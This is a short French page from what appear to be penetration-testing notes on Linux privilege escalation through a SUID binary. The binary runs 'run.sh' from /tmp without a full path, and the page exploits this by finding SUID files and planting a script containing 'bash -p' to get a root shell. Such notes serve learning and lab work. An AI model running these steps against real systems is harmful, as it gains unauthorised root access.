---
icon: id-card
---

# Binaire SUID (fichier introuvable) - Élévation de privilèges Linux

#### Surmontage des privilèges pour rechercher des fichiers avec des droits SUID :

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (1775).png" alt=""><figcaption></figcaption></figure>

#### Exécution d'un binaire cherchant un fichier "run.sh" dans le répertoire /tmp sans route spécifique.

<figure><img src="../../.gitbook/assets/image (1776).png" alt=""><figcaption></figcaption></figure>

#### Création du fichier "run.sh" dans /tmp avec le contenu suivant pour obtenir un shell root :

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (1777).png" alt=""><figcaption></figcaption></figure>
